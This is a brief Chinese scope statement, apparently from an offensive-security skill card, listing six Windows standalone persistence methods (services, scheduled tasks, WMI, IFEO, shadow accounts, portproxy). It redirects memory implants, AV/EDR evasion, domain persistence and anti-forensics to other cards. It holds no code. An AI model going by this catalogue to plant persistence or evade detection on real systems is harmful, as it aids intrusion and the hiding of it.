本卡只管 Windows 单机落地型驻留的六条主路（服务 / schtasks / WMI / IFEO / 影子账户 / portproxy）；服务端进程内无文件驻留归 `memory-shell-implant`，落地被查杀归 `av-edr-evasion`，域级驻留归 `ad-domain-dominance`，抹痕迹归 `anti-forensics`。
